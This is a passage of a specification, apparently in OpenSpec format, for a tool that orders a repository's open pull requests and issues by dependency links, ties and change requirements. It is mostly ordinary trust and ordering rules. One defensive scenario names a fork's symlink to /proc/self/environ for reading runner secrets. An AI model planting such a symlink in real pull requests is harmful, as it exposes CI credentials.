## Purpose

The sequencer recommends the order in which a repository's open work is
specified, implemented, reviewed and merged. Its script computes the order
with no model, from the repository's open pull requests and issues and,
where they exist, its open OpenSpec changes. One rule, that a change whose
code calls another change's code is built after it, needs a model, and
runs only where one is available. The script publishes the order in one
issue's body and a block in each ordered item's body, and names each
reviewer's next review. Where items wait on each other in a loop, it
puts them in the order that breaks the fewest rules, or, for more than 20,
in an order that ignores every citation of one change by another; a person
who is a writer can choose which goes first. It recommends and never merges.

These terms hold throughout this spec:

- **The script** is the skill's script. **A caller** is whatever runs it:
  an agent in a session, the skill's CI workflow, or an Igor, one of the AI
  teammates of adamstallard/igor, whose Sequencer role adamstallard/igor#231
  describes.
- **An item** is an open issue or open pull request that the order holds.
  An item's **number** is its issue or pull request number, and its
  **repository** is the `owner/repo` name of the repository that holds it.
- One item is **opened earlier** than another when GitHub's creation time
  for it is earlier. Where the times are equal, the earlier is the one
  with the lower number.
- **A time** in the order's text is a UTC minute, written as
  `2026-11-24 10:00 UTC`.
- Two members of one cycle share a place; of them, **the later in the
  order** is the later in the cycle's order.
- **The order's issue** is the one issue whose body holds the whole order:
  one line per item, naming by number the items it waits on, through
  edges and merge waits alike, and below those lines one list of edges
  not counted.
- **A change** is an OpenSpec change: a directory under `openspec/changes/`
  other than `archive/`. **An open change** is one on its repository's default branch, or one
  in an open pull request's diff against its base, if the pull request's
  head still holds it. A change **belongs to** at most one open pull request.
  Its candidates are the open pull requests whose diff against their base
  adds or changes a file in the change's directory, a file their head
  still holds; only those writers opened count, unless writers opened
  none. Of the candidates, the change belongs to one that builds on no
  other candidate, and where several build on none, to the earliest
  opened of those; where every candidate builds on another, it belongs
  to the earliest opened candidate. The order places the change where it
  places the pull request it belongs to. One pull request **builds on** another when its base branch is
  the other's head branch, or when a `Builds on:` line in a `proposal.md`
  in its diff names the other in its parentheses, or through a chain of
  such links.
- **A change's requirement** is a requirement that the change's delta adds,
  or renames onto a new name, and that no spec on its repository's default
  branch holds.
- **An explicit link** is a `Depends on` line in a body, a `Builds on:`
  line in a change's `proposal.md`, or a GitHub "blocked by" relation,
  which GitHub records only between two issues, as *Explicit links order the items they connect*
  and *A Depends on line names items by number, with or without their
  repository* define.
- **A pull request is tied to an issue** when GitHub's closing
  references say it closes the issue, or a line in its body names the issue
  as `Part of #<number>` or after one of GitHub's closing keywords
  (`close`, `closes`, `closed`, `fix`, `fixes`, `fixed`, `resolve`,
  `resolves`, `resolved`, each in any letter case, while `Part of` is
  case-sensitive). Such a line follows every rule of a
  `Depends on` line, with its own words in place of `Depends on `, and a
  keyword repeated before a later reference, as in `Closes #10, closes
  #123`, adds that reference to the line's list.
- **An outside item** is an issue or pull request that an explicit link
  or a tie names, in a repository whose items the order does not hold.
- **An edge** is a rule's finding that one item comes after another, with
  its **reason**; a finding that an item comes after itself is no edge. **A cycle** is a set of
  two or more items in which edges lead from each item to every other,
  directly or through other members. It includes every item that edges join
  to its members in this way, and an order can hold several cycles. **A citation** is an edge that *A
  change that names another change's requirement comes after it* gives. An order of a
  cycle's members **breaks a pair** of them when it places one before the
  other though an edge puts it after; the pair counts once, however many
  such edges it has. **A merge wait**, set by *Pull requests that change the
  same files merge one after another*, is not an edge.
- **A writer** is an account with write access to the repository that
  holds the item or comment in question, or, within the limits of *Only
  the Apps the workflow trusts count as writers*, a trusted App's bot
  account.
- **A statement of a read not made** is a sentence in the order's issue
  that says a read was not made: `Permissions were not read: writers are
  counted by author association.` or `"Blocked by" relations were not
  read.`
- **A change's hash** is a hash of every file under the change's
  directory, read from the default branch or pull request head the change
  is read from.
- **The model step** applies the one rule that needs a model: a change
  whose code will call another change's code is built after it. **A pair
  of changes** is two changes belonging to two different open pull
  requests, each opened by a writer. So a change on the default branch
  that belongs to no open pull request, which is not placed (*A change
  already on the default branch is not placed*), is in no pair, and
  neither is one belonging to a pull request no writer opened; and **a code edge** is an edge the model step found.
- **An edges file** is the model step's output, a JSON object:

  ```json
  {"changes": [{"repository": "octo/app", "name": "add-claims-table", "hash": "9c1d"},
               {"repository": "octo/app", "name": "claim-retries", "hash": "3f2a"}],
   "pairs": [[{"repository": "octo/app", "name": "add-claims-table"},
              {"repository": "octo/app", "name": "claim-retries"}]],
   "code_edges": [{"after": {"repository": "octo/app", "name": "claim-retries"},
                   "before": {"repository": "octo/app", "name": "add-claims-table"},
                   "reason": "claim-retries calls claim_item(), which add-claims-table adds"}]}
  ```

  `pairs` holds the pairs of changes the model step checked, `code_edges`
  the code edges it found, and `changes` the hash each change a pair names
  had when the model step read it.
- **`order`** is the script's command that prints the order,
  **`publish`** the one that edits bodies, itself or through the
  workflow, and **`setup-ci`** the one that
  writes the workflow and pins the order's issue.
- **A change's key** is two lowercase letters or digits that stand for
  the change in the order's issue's record of checked pairs, kept while
  the change stays in that record's legend. A new key is `00` in an empty legend, and otherwise the one after the
  highest in it, counting `0`-`9` then `a`-`z` in each place, or,
  past `zz`, the lowest free key. The rows of `code edges:` sort by their
  first key, then their second, and those of `unchecked:` by their first
  key, each row naming its other keys in ascending order.
- **A row of `unchecked:`** is a list, `X: Y Z`, holding the pairs of X
  with each change named, each keyed lower than X; or an all-but row,
  `X * -Y -Z`, holding the pairs of X with every other change, keyed lower
  or higher, but those named after a `-`, exactly the ones checked with
  X. A row covers the pairs it holds. A row's length is its characters, less any
  ` failed <date>` mark.
- **A Sequencer Igor** is an Igor in the Sequencer role.

## ADDED Requirements

### Requirement: The order holds every open pull request and the issues linked to the work

The order SHALL hold each open pull request and, of the open issues, only
those that an explicit link connects to another open issue or pull request through an edge that
counts (see *Only edges set by writers count*), and those that an open
pull request a writer opened is tied to; the order's issue is never an
item. Only writers' links and ties bring issues in, since otherwise anyone
could make the script write blocks into writers' issues.

#### Scenario: An issue linked to nothing is not ordered

- **WHEN** an open issue has no explicit link to or from another issue or
  pull request, and no open pull request is tied to it
- **THEN** the order does not hold it, and its body gets no block

#### Scenario: A blocked issue is ordered

- **WHEN** open issue #12, opened by a writer, has the line `Depends on #9`
- **THEN** the order holds both #12 and #9

#### Scenario: The order's issue is never ordered

- **WHEN** the order's issue is #40, and #12's body has the line
  `Depends on #40`
- **THEN** the order does not hold #40, and #40's body gets no item block

### Requirement: An issue takes the place of an open pull request tied to it

Where open pull requests that writers opened are tied to an issue, the
issue SHALL share the place of the earliest opened of them, and its
block SHALL name that pull request. Each of them SHALL come after what the
issue comes after, and what comes after the issue SHALL come after each of
them, but edges between the issue and them SHALL be dropped.

#### Scenario: A pull request and the issue it closes share a place

- **WHEN** open pull request #50 closes issue #43, and #50 is third in the
  order
- **THEN** #43 is third too, and its block says it is closed by #50

#### Scenario: A pull request doing part of an issue's work takes its place

- **WHEN** #108's body holds the line `Part of #107 and #112`, no other
  open pull request is tied to either, and #108 is third in the order
- **THEN** #107 and #112 are third too, and each one's block says #108 does
  part of it

#### Scenario: A stacked pull request's Closes line ties it

- **WHEN** #64's base is the branch `spec/inquisitor`, so GitHub gives it
  no closing reference, and its body holds the line `Closes #43`
- **THEN** #64 is tied to #43, and #43 shares #64's place

#### Scenario: A closing keyword in capitals ties

- **WHEN** #64's base is the branch `spec/inquisitor`, and its body holds
  the line `CLOSES #43`
- **THEN** #64 is tied to #43, and #43 shares #64's place

#### Scenario: A lower-case `part of` ties nothing

- **WHEN** #108's body holds the line `part of #107`, and nothing else
  links #107
- **THEN** the order does not hold #107, since prose names issues as
  `part of #107` too, and prose ties nothing

#### Scenario: Naming an issue in prose ties no pull request to it

- **WHEN** #108's body says `Implements the docs part of #107` and holds no
  `Part of` line, and nothing else links #107
- **THEN** the order does not hold #107

#### Scenario: An issue two pull requests close follows the one opened earlier

- **WHEN** #50 and #57 both close issue #43, and #50 was opened earlier
- **THEN** #43 shares #50's place, and its block names #50

#### Scenario: An issue's own link moves onto every pull request tied to it

- **WHEN** #43's body says `Depends on #61`, #50 closes #43, and #51 says
  `Part of #43`
- **THEN** #50 and #51 both come after #61, and #43 shares the place of
  whichever of them was opened earlier

#### Scenario: An issue that depends on its own parts sets no cycle

- **WHEN** #107's body says `Depends on #108, #109`, and #108 and #109
  each say `Part of #107`
- **THEN** #107's edges after #108 and #109 are dropped, so neither of
  them comes after the other, and #107 shares the place of whichever was
  opened earlier

#### Scenario: An item after an issue comes after every pull request tied to it

- **WHEN** #108 and #109 say `Part of #107`, #110 closes #107, and #70's
  body says `Depends on #107`
- **THEN** #70 comes after #108, #109 and #110

#### Scenario: An outside author's closing reference moves nothing

- **WHEN** `zed`, without write access, opens #48 saying `Fixes #43`, and
  #50, opened later by a writer, also closes #43
- **THEN** #43 shares #50's place, not #48's, and gains no place from #48
  alone, and #48's line lists its tie to #43 as not counted, opened by
  `zed`, and #48's line does not say `tied to no issue`

#### Scenario: A trusted App's pull request counts as a writer's

- **WHEN** the workflow's `SEQUENCER_TRUSTED_APPS` setting lists `octo-agent`, and
  `octo-agent[bot]` opens #90, #90's body holds the line `Part of #43`, and no other pull
  request is tied to #43
- **THEN** #43 shares #90's place

### Requirement: A pull request tied to no issue is listed

Each open pull request with no tie to any issue SHALL say so on its line
in the order's issue. A tie that moves nothing, such as one to another
repository's issue, still counts as a tie. A tie from a pull request no
writer opened SHALL be listed as not counted, with its author, as an
edge set by an item no writer opened is, and it still keeps the pull
request from saying `tied to no issue`.

#### Scenario: A pull request tied to no issue is listed

- **WHEN** draft pull request #64 closes no issue and names none in a
  `Part of` or `Closes` line, though issue #43 is the work it does
- **THEN** #64 is listed although it is a draft: its line in the order's
  issue says `tied to no issue`

#### Scenario: A tie to another repository's issue moves nothing

- **WHEN** #64's body holds the line `Part of octo/lib#7`, and nothing else
  ties #64 to an issue
- **THEN** `octo/lib#7` gets no place, and #64's line in the order's issue
  does not say `tied to no issue`

### Requirement: A closing line naming several issues says which GitHub will not close

Where a line starting with a closing keyword, in the body of a pull
request into the default branch, names an issue that GitHub's closing
references for the pull request do not hold, the pull request's block
SHALL name that issue without putting its number right after a closing
keyword, so GitHub does not read the note as closing it.

#### Scenario: A second issue after one keyword is named

- **WHEN** #108, into the default branch, says `Closes #10, #123`, and
  GitHub's closing references for #108 hold only #10
- **THEN** #108 is tied to #10 and #123, and its block says
  `` #123 is not among GitHub's closing references: write `Closes` before it ``

#### Scenario: A stacked pull request gets no closing note

- **WHEN** #64, into #25's branch, says `Closes #10, #123`
- **THEN** #64's block has no `is not among GitHub's closing references`
  line

### Requirement: Each change is read from the head of the pull request it belongs to

Where several open pull requests' heads hold one change's directory, the
script SHALL read the change, and compute its hash, from the head of the
pull request it belongs to, as the terms above define, and ignore the
other copies.

#### Scenario: A stacked pull request's older copy is ignored

- **WHEN** #25 adds the change `inquisitor`, so the change belongs to #25,
  and #64, stacked on #25, also changes a file in
  `openspec/changes/inquisitor/`
- **THEN** the script reads and hashes `inquisitor` from #25's head, and
  #64's copy sets no edge and no hash

#### Scenario: A pull request that builds on a newer one does not take its change

- **WHEN** #122 adds the change `github-app-relay-token`; #64, opened
  before #122 and into the same base branch, says in its `proposal.md`
  `Builds on: github-app-relay-token (adamstallard/shared-skills#122)`;
  and #64 merges in #122's branch, so #64's diff holds that change too
- **THEN** the change belongs to #122, and the script reads and hashes it
  from #122's head

#### Scenario: A change whose candidates all build on another goes to the earliest opened

- **WHEN** #110 and #111, both opened by writers, change files in the
  change `x`; #110, opened first, has a `proposal.md` line naming #111
  after `Builds on:`, and #111 one naming #110
- **THEN** `x` belongs to #110, and the script reads and hashes it from
  #110's head

#### Scenario: A change archived on its pull request's head is not open

- **WHEN** #82's head, the only place holding the change `claims`, moves
  it under `openspec/changes/archive/`, and #90's change modifies a
  requirement `claims` adds
- **THEN** `claims` is not an open change, and #90 gains no edge from it

### Requirement: A change already on the default branch is not placed

A change on its repository's default branch that belongs to no open pull
request SHALL
not be placed, since it merged before every item, and an edge to it SHALL
be dropped.

#### Scenario: An edge to a merged change is dropped

- **WHEN** the change `claims` is on the default branch with no open pull
  request, and #90's change modifies a requirement `claims` adds
- **THEN** `claims` has no place in the order, and #90 gains no edge from
  it

### Requirement: The script reads OpenSpec changes only through the OpenSpec CLI

The script SHALL read each open change's requirements and deltas only
through OpenSpec's CLI, from each pull request's head as fetched files,
never a checkout. It SHALL use the CLI only at 1.16.1 or later, because an
earlier CLI can drop requirements without saying so. With an older or missing CLI, the script
SHALL apply no rule that reads a change's requirements or deltas, and,
where some open change exists, the order's issue SHALL say requirements'
dependencies were not checked, and why.

#### Scenario: A missing CLI checks no requirement

- **WHEN** `openspec` is not on the path, and two open pull requests hold
  changes
- **THEN** no edge comes from a change's requirements, and the order's
  issue says requirements' dependencies were not checked, because OpenSpec is not
  installed

#### Scenario: A change is read without checking out its head

- **WHEN** the script reads #90's change from #90's head
- **THEN** it reads fetched files, and the working tree and `HEAD` are as
  they were

#### Scenario: An old CLI checks no requirement

- **WHEN** the script runs where `openspec --version` prints `1.14.3`, and
  two open pull requests hold changes
- **THEN** no edge comes from a change's requirements, and the order's
  issue says
  `Dependencies between requirements were not checked: OpenSpec 1.16.1 or
  later is not installed (this one is 1.14.3).`

### Requirement: The CLI reads the default branch's OpenSpec settings

The script SHALL run the CLI with `openspec/config.yaml` and
`openspec/schemas/` from the default branch, never a pull request's,
because those choose how the CLI reads files and a fork's pull request
could change them.

#### Scenario: A fork's settings are not used

- **WHEN** a fork's pull request #95 changes `openspec/config.yaml`
- **THEN** the script reads every change, #95's included, with the
  default branch's `openspec/config.yaml`

#### Scenario: A fork's schemas are not used

- **WHEN** a fork's pull request #95 adds a schema under
  `openspec/schemas/`
- **THEN** the script reads every change, #95's included, with the
  default branch's `openspec/schemas/` and not #95's schema

### Requirement: A change holding anything but files and directories is not checked

Where a change's directory on a pull request's head holds a symlink, or any
entry but a regular file or directory, the script SHALL read none
of that change's files and write none to disk, the change SHALL be in no
pair and have no hash, and the order's issue SHALL list it as not checked,
saying why, since a symlink can point at a secret on the runner. The change's
pull request SHALL still be placed by explicit links outside the change's
files and by its opening time, and given merge waits.

#### Scenario: A fork's symlink is never followed

- **WHEN** a fork's pull request #95 holds its change's `proposal.md` as a
  symlink to `/proc/self/environ`
- **THEN** the order's issue lists #95's change as not checked, because it
  holds a symlink, and the script reads none of its files and writes none
  to disk

#### Scenario: A pull request whose change holds a symlink is still placed

- **WHEN** #96, which a writer opened, holds its change's `tasks.md` as a
  symlink, and its body holds the line `Depends on #90`; #90, which a
  writer opened earlier, and #96 both change `src/claims.py`
- **THEN** the order's issue lists #96's change as not checked, #96 comes
  after #90 with the reason `after #90: depends on it`, and #96's block
  names a merge wait on #90

### Requirement: A change the OpenSpec CLI refuses is listed as not checked

Where the OpenSpec CLI runs on a change but refuses it, the script SHALL
apply no rule that reads that change's requirements or deltas, and the
order's issue SHALL list the change as not checked, with the CLI's reason.

#### Scenario: A change the CLI refuses is not counted as checked

- **WHEN** `openspec show --json` refuses #93's change, and #82 and #90
  hold changes it reads
- **THEN** the order's issue lists #93's change as not checked, quoting the
  CLI's reason

### Requirement: A change that modifies another change's requirement comes after it

A change whose delta modifies, removes or renames another open change's
requirement SHALL come after that change.

#### Scenario: A modifying change waits for the one that adds the requirement

- **WHEN** #82's change adds *An open condition never ends a running
  service*, and #90's change modifies it
- **THEN** #90 comes after #82, with the reason
  `` after #82: modifies its `An open condition never ends a running service` ``

#### Scenario: Removing or renaming another change's requirement orders it too

- **WHEN** #91's change removes a requirement #82's change adds, and #93's
  renames another of #82's
- **THEN** both #91 and #93 come after #82

### Requirement: A change that names another change's requirement comes after it

A change SHALL come after another open change when the first change's
files, outside its own deltas' requirement headers and renames' FROM and TO
lines, hold the full title of one of the other's requirements, in the sense
*A change's requirement* has above. The title and the files SHALL be compared
character for character, except that each run of whitespace, line breaks
included, counts as one space, because long titles are often split over
two lines.

#### Scenario: A citing change waits for the cited one

- **WHEN** #91's `tasks.md` names *An open condition never ends a running
  service*, which #82's change adds
- **THEN** #91 comes after #82, with the reason
  `` after #82: cites its `An open condition never ends a running service` ``

#### Scenario: A title wrapped over two lines is a citation

- **WHEN** #82's change adds *An open condition never ends a running
  service*, and #91's `tasks.md` names it with a line break and two spaces
  between `running` and `service`
- **THEN** #91 comes after #82, with the reason
  `` after #82: cites its `An open condition never ends a running service` ``

#### Scenario: A title that differs in more than whitespace is no citation

- **WHEN** #82's change adds *An open condition never ends a running
  service*, and #91's `tasks.md` names it in only one of these forms: all
  in lower case; with `running` in backticks; with `running` in asterisks;
  or with `running` split by a hyphen at a line's end
- **THEN** #91 gets no edge after #82 from that title

#### Scenario: A change's own delta header is no citation

- **WHEN** #82's change adds *Retries back off*, and the only place #91's
  change holds that title is the header of a requirement #91 adds
- **THEN** #91 gets no edge after #82 from that title

#### Scenario: A rename's own lines are no citation

- **WHEN** #82's change adds *Retries back off*, and #91's change holds
  those words only in a rename in its deltas: either as the new title, on
  the TO line, or inside the old title *Retries back off twice*, on the
  FROM line
- **THEN** #91 gets no edge after #82 from that title

#### Scenario: A requirement already in force orders nothing

- **WHEN** #91 names a requirement that the default branch's specs hold
- **THEN** that citation gives no edge

### Requirement: Explicit links order the items they connect

An item SHALL come after each item that a `Depends on` line in its body
says it waits on, an issue after each issue that a GitHub "blocked by"
relation says it waits on, the pull request a change
belongs to after the pull request each `Builds on:` line in the change's
`proposal.md` names,
and a pull request after the open pull request whose head branch is its
base branch; a `Builds on:` line naming an issue gives no edge and is
listed as not counted.

#### Scenario: A Depends on line orders two issues

- **WHEN** #12's body holds the line `Depends on #9, #10 and #11`
- **THEN** #12 comes after #9, #10 and #11, with the reasons `after #9:
  depends on it`, `after #10: depends on it` and `after #11: depends on it`

#### Scenario: A Builds on line orders a stacked change

- **WHEN** #64's change's `proposal.md` says
  `Builds on: inquisitor (adamstallard/shared-skills#25)`, in the
  repository adamstallard/shared-skills
- **THEN** #64 comes after #25, with the reason `after #25: builds on it`

#### Scenario: A stacked pull request comes after its base

- **WHEN** #101's base branch is #100's head branch, and neither names
  the other in a `Builds on:` or `Depends on` line
- **THEN** #101 comes after #100, with the reason `after #100: builds on
  its branch`

#### Scenario: A Builds on line naming an issue is listed

- **WHEN** #64's change's `proposal.md` says
  `Builds on: claims (adamstallard/shared-skills#43)`, and #43 is an issue
- **THEN** #64 gains no edge from it, and #64's line says
  `not counted: builds on #43, an issue`

#### Scenario: A blocked-by relation orders two issues

- **WHEN** GitHub records #14 as blocked by #11
- **THEN** #14 comes after #11, with the reason `after #11: blocked by it`

#### Scenario: A link to a closed item orders nothing

- **WHEN** #12's body holds the line `Depends on #9`, and #9 is closed
- **THEN** #12 gains no edge from it, and the order does not hold #9

### Requirement: A Depends on line names items by number, with or without their repository

A `Depends on` line SHALL be a body line, outside code fences, starting
`Depends on ` (case-sensitive), then `#<number>` or `<owner>/<repo>#<number>`
references separated by commas or `and`, `<owner>` holding letters,
digits and `-`, `<repo>` adding `.` and `_`. The references SHALL end
at the first other text, which is ignored. A reference naming in
full the line's own repository, in either letter case, SHALL read as
`#<number>`. A
`Builds on:` line's parentheses SHALL follow the same rules.

#### Scenario: A reference naming this repository in full orders like a short one

- **WHEN** #12's body, in the repository adamstallard/shared-skills, holds
  the line `Depends on adamstallard/shared-skills#9`
- **THEN** #12 comes after #9, with the reason `after #9: depends on it`

#### Scenario: A repository name in other letter case orders like a short one

- **WHEN** #12's body, in the repository adamstallard/shared-skills, holds
  the line `Depends on AdamStallard/Shared-Skills#9`
- **THEN** #12 comes after #9, with the reason `after #9: depends on it`

#### Scenario: A lowercase depends on line is no link

- **WHEN** #12's body holds the line `depends on #9`, and no other line
  names #9
- **THEN** it gives no edge

#### Scenario: Text after the references is ignored

- **WHEN** #12's body holds the line `Depends on #9 (the schema)`
- **THEN** #12 comes after #9, with the reason `after #9: depends on it`

#### Scenario: A reference with a mention in it is no reference

- **WHEN** #12's body holds the line `Depends on @org/team#1`
- **THEN** it gives no edge, is not listed as not counted, and the
  order's issue writes no `@org/team`

#### Scenario: A Depends on line in a code fence is ignored

- **WHEN** the only `Depends on #9` in #12's body is inside a code fence
- **THEN** it gives no edge

### Requirement: A link to an outside item is listed as not counted

An explicit link or a tie naming an outside item SHALL move nothing and
bring no issue into the order. The order's issue SHALL list such an explicit
link as not counted, on its item's line or, where the order does not
hold that item, in its list of edges not counted, writing the outside
item as `<owner>/<repo>#<number>` text, which GitHub links, when a writer
opened the item holding the link, otherwise as inline code. The
script SHALL make no request to an outside item's repository.

#### Scenario: A Depends on line naming another repository is listed and orders nothing

- **WHEN** pull request #12's body holds the line
  `Depends on #9 and octo/lib#7`
- **THEN** #12 comes after #9, and #12's line in the order's issue says
  `not counted: depends on octo/lib#7, in another repository`, where
  GitHub shows `octo/lib#7` as a link, as it does on every such line
- **AND** the script makes no request about `octo/lib#7`, and lists the
  link whether `octo/lib#7` is open or closed

#### Scenario: A blocked-by relation to another repository's issue is listed

- **WHEN** GitHub records the issue #14 as blocked by the issue
  `octo/lib#7`, in a public repository
- **THEN** #14's line says
  `not counted: blocked by octo/lib#7, in another repository`

#### Scenario: An outside link from an outside author is inert

- **WHEN** `zed`, who is not a writer, opened issue #15 with the line
  `Depends on octo/lib#7`
- **THEN** the order's issue lists #15's link in its list of edges not
  counted, writing `octo/lib#7` as inline code, which GitHub shows as no
  link

#### Scenario: A Builds on line naming another repository is listed

- **WHEN** #64's change's `proposal.md` says
  `Builds on: claims (octo/lib#31)`, in the repository
  adamstallard/shared-skills
- **THEN** #64's line says
  `not counted: builds on octo/lib#31, in another repository`

#### Scenario: An issue whose only link names another repository is not ordered

- **WHEN** open issue #12's only explicit link is the body line
  `Depends on octo/lib#7`, and no open pull request is tied to #12
- **THEN** the order does not hold #12, and the order's issue lists
  `#12: depends on octo/lib#7, in another repository` as not counted

### Requirement: A token that cannot read permissions counts writers by association

Where the script's token cannot read another account's permission, it SHALL
count as a writer the author of an issue, pull request, review or comment whose
`author_association` is OWNER, MEMBER or COLLABORATOR, and the order's issue SHALL say `Permissions were not read: writers are counted by author
association.`

#### Scenario: A token that cannot read permissions counts collaborators

- **WHEN** the script's token cannot read another account's permission,
  and `li`, whose `author_association` on #82 is COLLABORATOR, opened #82
- **THEN** #82 counts as opened by a writer, and the order's issue says
  `Permissions were not read: writers are counted by author association.`

### Requirement: Only the Apps the workflow trusts count as writers

The script SHALL count as a writer the bot account `<slug>[bot]` of each
App whose slug the default branch's workflow lists in
`SEQUENCER_TRUSTED_APPS`, for the issues
and pull requests that bot opens and the reviews it submits, and SHALL
let it pass `setup-ci`'s writer check. It SHALL
count no other App's bot account. Where GitHub's GraphQL API gives an
author's login without `[bot]`, the script SHALL take the author as the
bot account `<login>[bot]` only when its `__typename` is `Bot`.

#### Scenario: An App the workflow does not list is no writer

- **WHEN** the workflow's `SEQUENCER_TRUSTED_APPS` setting lists only `octo-agent`,
  and `zed-app[bot]` opened #131
- **THEN** #131 counts as opened by no writer

#### Scenario: A person whose login is a trusted App's slug is no App

- **WHEN** the workflow's `SEQUENCER_TRUSTED_APPS` setting lists `octo-agent`, and
  the user `octo-agent`, whose GraphQL `__typename` is `User` and who has
  no write access, opened #134
- **THEN** #134 counts as opened by no writer

### Requirement: The trusted Apps are read from the default branch's workflow

The workflow's `SEQUENCER_TRUSTED_APPS` setting, a top-level `env:`
entry of `.github/workflows/sequencer.yml`, is a space-separated list of
App slugs. Whoever runs the script, it SHALL read
the setting from the default branch's file, never from a pull request's
head, and with no such file SHALL trust no App.

#### Scenario: A pull request cannot trust its own App

- **WHEN** `zed-app[bot]` opens #132, whose branch adds `zed-app` to its
  own copy of the workflow's `SEQUENCER_TRUSTED_APPS` setting, and the
  default branch's workflow does not list `zed-app`
- **THEN** #132 counts as opened by no writer

#### Scenario: Without the workflow no App is trusted

- **WHEN** the default branch holds no `.github/workflows/sequencer.yml`,
  and `octo-agent[bot]` opens #133
- **THEN** #133 counts as opened by no writer

### Requirement: setup-ci trusts the machine's github-app Apps and each App it is told to

`setup-ci` SHALL fill the workflow's `SEQUENCER_TRUSTED_APPS` setting with the
slug, from the `<slug>[bot]` name in `<identity>.bot.json`, of each
github-app identity on the machine whose installation includes the
repository setup-ci runs in. Read access is not enough, since an
installation token reads any public repository. Each
`--trust-app <slug>` SHALL add that slug. It SHALL also keep each slug
the default branch's workflow lists, so only a hand edit of the workflow
removes an App.

#### Scenario: setup-ci lists the App of a github-app identity

- **WHEN** github-app's state directory holds `agent.bot.json`, whose name
  is `octo-agent[bot]`, and `other.bot.json`, whose name is
  `other-app[bot]`; `agent`'s installation includes the repository, which
  is public, and `other`'s does not, though its token can read it; and
  `setup-ci` runs
- **THEN** the workflow it writes lists `octo-agent`, and not `other-app`,
  in `SEQUENCER_TRUSTED_APPS`

#### Scenario: --trust-app trusts an App that is not on the machine

- **WHEN** `setup-ci --trust-app octo-igor` runs on a machine where
  `agent`, named `octo-agent[bot]`, is the only identity whose App is
  installed on the repository
- **THEN** the workflow it writes lists `octo-agent` and `octo-igor` in
  `SEQUENCER_TRUSTED_APPS`

#### Scenario: setup-ci with no qualifying App trusts none

- **WHEN** the default branch holds no `.github/workflows/sequencer.yml`,
  no github-app identity on the machine has its App installed on the
  repository, and `setup-ci` runs with no `--trust-app`
- **THEN** the workflow it writes has an empty `SEQUENCER_TRUSTED_APPS` setting, and
  the script trusts no App

#### Scenario: setup-ci keeps the Apps the default branch's workflow lists

- **WHEN** the default branch's workflow lists `octo-igor`, which no
  identity on the machine holds, in `SEQUENCER_TRUSTED_APPS`, and
  `setup-ci --force` runs, replacing that workflow, on a machine whose only
  identity with its App installed on the repository is `agent`, named
  `octo-agent[bot]`
- **THEN** the workflow it writes lists `octo-igor` and `octo-agent`

### Requirement: Sessions and Igors apply the fallbacks for reads the order's issue says were not made

Where the default branch holds
`.github/workflows/sequencer.yml`, a run in a session, or an Igor's run,
SHALL apply the fallback for each read that the order's issue says was
not made, such as `Permissions were not read: …`, and any fallback the
caller's own token needs, so that its `order` gives the order the
workflow publishes, but for what its own token cannot read.

#### Scenario: A session counts writers as the workflow did

- **WHEN** the default branch holds `.github/workflows/sequencer.yml`, the
  order's issue says `Permissions were not read: writers are counted by
  author association.`, and a session whose token can read permissions
  runs `order`
- **THEN** the session counts writers by author association, as the
  workflow does

#### Scenario: A session with no statements uses its own token

- **WHEN** the default branch holds the workflow, the order's issue holds
  no statement of a read not made (no line such as `Permissions were not
  read: …`), and a session whose token cannot read
  permissions runs `order`
- **THEN** it counts writers by author association, and its order says
  `Permissions were not read: writers are counted by author association.`

### Requirement: The workflow, and callers without it, read with their own token

A workflow run, and any caller where the default branch holds no
`.github/workflows/sequencer.yml`, SHALL use only its own token's reads,
whatever statements of reads not made the order's issue holds.

#### Scenario: A session without the workflow ignores the statements

- **WHEN** the default branch holds no `.github/workflows/sequencer.yml`,
  the order's issue says `Permissions were not read: writers are counted
  by author association.`, and a session whose token can read permissions
  publishes
- **THEN** it counts writers by permission, and the order's issue no
  longer says permissions were not read

#### Scenario: The workflow reads with its own token

- **WHEN** the order's issue says `Permissions were not read: writers are
  counted by author association.`, and a workflow run whose token can
  read permissions publishes
- **THEN** it counts writers by permission, and the order's issue no
  longer says permissions were not read

### Requirement: Relations the token cannot read are named

Where the script's token cannot read "blocked by" relations, the script
SHALL order by the other links alone, and the order's issue SHALL say
`"Blocked by" relations were not read.` Otherwise, the order's issue SHALL
name each item whose `totalBlockedBy`, GitHub's count of its open and
closed blockers, exceeds the count of blockers it may name: those the
token read, open and closed, but for private blockers in other
repositories, as in
`Items with "blocked by" relations not listed: #15, #22.`

#### Scenario: A token that cannot read relations orders by lines

- **WHEN** the script's token cannot read "blocked by" relations, GitHub
  records #14 as blocked by #11, and #12's body says `Depends on #9`
- **THEN** #12 comes after #9, #14 gains no edge from #11, and the order's
  issue says `"Blocked by" relations were not read.`

#### Scenario: An item with a blocker the token cannot see is named

- **WHEN** the script's token can read "blocked by" relations, and GitHub
  counts two blockers for #15 but lists only #11
- **THEN** #15 comes after #11, and the order's issue says
  `Items with "blocked by" relations not listed: #15.`

#### Scenario: A listed closed blocker leaves its item unnamed

- **WHEN** the script's token can read "blocked by" relations, and GitHub
  counts one blocker for #16 and lists it, #9, which is closed
- **THEN** #16 gains no edge from #9, as no closed item gives one, and the
  order's issue does not name
  #16 among the items with relations not listed

### Requirement: A pull request whose changed files GitHub cuts short is named

GitHub lists at most 3,000 of a pull request's changed files, so a pull
request with 3,000 listed may have more. The script SHALL order by the
files listed, and the order's issue SHALL name each pull request with
3,000 listed, as in `Pull requests whose changed files GitHub may have cut
short: #96.`

#### Scenario: A pull request with 3,000 listed files is named

- **WHEN** GitHub lists 3,000 changed files for #96
- **THEN** the order places #96 by those files, and the order's issue says
  `Pull requests whose changed files GitHub may have cut short: #96.`

### Requirement: A private blocker in another repository is never listed

The order's issue SHALL NOT name the blocker of a "blocked by" relation,
held in another repository, when GitHub gives that repository's visibility as other than public, even where the
script's token can read it and *A link to an outside item is listed as not
counted* would list it, because the order's issue reaches every reader
of this repository, including those who cannot read the other one.

#### Scenario: A session's token reads a private blocker

- **WHEN** the default branch holds the workflow, GitHub records #15 as
  blocked by `octo/secret#4`, a private repository's issue, and counts
  one blocker for #15, and a session
  whose token can read `octo/secret` runs `order`
- **THEN** its order, like the workflow's, does not name `octo/secret#4`
  and says `Items with "blocked by" relations not listed: #15.`

### Requirement: Only edges set by writers count

An edge SHALL count only when a writer opened every item that sets it:
for an edge from changes' files or the model step, both changes' pull
requests; for a `Depends on` line, its item; for a `Builds on:` line, its
change's pull request; for a pull request's base branch, that pull request;
for a blocked-by relation, the blocked item, whoever added the relation.
The order's issue SHALL list the edges that do not count, each with the
account that opened the item setting it.

#### Scenario: A Depends on line from an outside author is not counted

- **WHEN** issue #120, opened by `zed` who has no write access, says
